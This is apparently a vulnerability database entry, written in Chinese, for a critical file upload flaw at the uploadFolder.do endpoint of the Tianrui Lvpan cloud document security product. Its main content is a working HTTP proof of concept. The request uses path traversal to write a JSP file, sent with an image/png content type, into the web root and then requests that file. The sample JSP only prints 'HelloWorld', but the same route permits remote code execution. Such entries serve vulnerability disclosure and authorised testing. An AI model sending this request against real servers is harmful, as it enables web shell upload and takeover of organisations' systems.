---
title: 天锐绿盘云文档安全管理 uploadFolder 存在文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 天锐绿盾
product: 天锐绿盘
published: '2025-08-11 18:25:21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ab187cc8-a9a1-4f0a-86de-ecc3b3e813e6
biupoc_url: https://poc.biu.life/ti/mUcEV46nRFctIDnPVspHMy1wI1FYEKfu4enQj80ac4hYvqcNxmE23CkHqIowA6_g5GUhPlT4sr5q9RzBN5oPQckpMHPvMMXaKNUtTB8GQXSDrzbJ0_TQ4dSe71RV3cN2xxc
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%98%E4%BA%91%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%98%E4%BA%91%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86uploadFolder%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/4976257.html
- https://www.gm7.org/archives/38351
- https://security.zone.ci/secarticles/wx/493021.html
- https://www.ddpoc.com/DVB-2025-9837.html
- https://bdziyi.com/58774/
- https://github.com/hack007x/veil_poc
- https://www.tutusec.com/2660.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
---

# 天锐绿盘云文档安全管理 uploadFolder 存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mUcEV46nRFctIDnPVspHMy1wI1FYEKfu4enQj80ac4hYvqcNxmE23CkHqIowA6_g5GUhPlT4sr5q9RzBN5oPQckpMHPvMMXaKNUtTB8GQXSDrzbJ0_TQ4dSe71RV3cN2xxc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：天锐绿盘
- **收录日期**：2025-08-11 18:25:21
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /lddsm/service/../admin/activiti/uploadFolder.do?taskId=../webapps/ROOT/&relativepath=1&path=1 HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Length: [calculated_length]
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXqK9dR2yTv7wNpLm

------WebKitFormBoundaryXqK9dR2yTv7wNpLm
Content-Disposition: form-data; name="file"; filename="hello.jsp"
Content-Type: image/png

<% out.println("HelloWorld");%>
------WebKitFormBoundaryXqK9dR2yTv7wNpLm--

GET /hello.jsp HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36
Accept: */*
Connection: close
```

独立文件：[`pocs/2025/2025_天锐绿盘云文档安全管理-uploadfolder-存在文件上传漏洞.http`](../../pocs/2025/2025_天锐绿盘云文档安全管理-uploadfolder-存在文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ab187cc8-a9a1-4f0a-86de-ecc3b3e813e6
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%98%E4%BA%91%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%98%E4%BA%91%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86uploadFolder%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/4976257.html
- https://www.gm7.org/archives/38351
- https://security.zone.ci/secarticles/wx/493021.html
- https://www.ddpoc.com/DVB-2025-9837.html
- https://bdziyi.com/58774/
- https://github.com/hack007x/veil_poc
- https://www.tutusec.com/2660.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
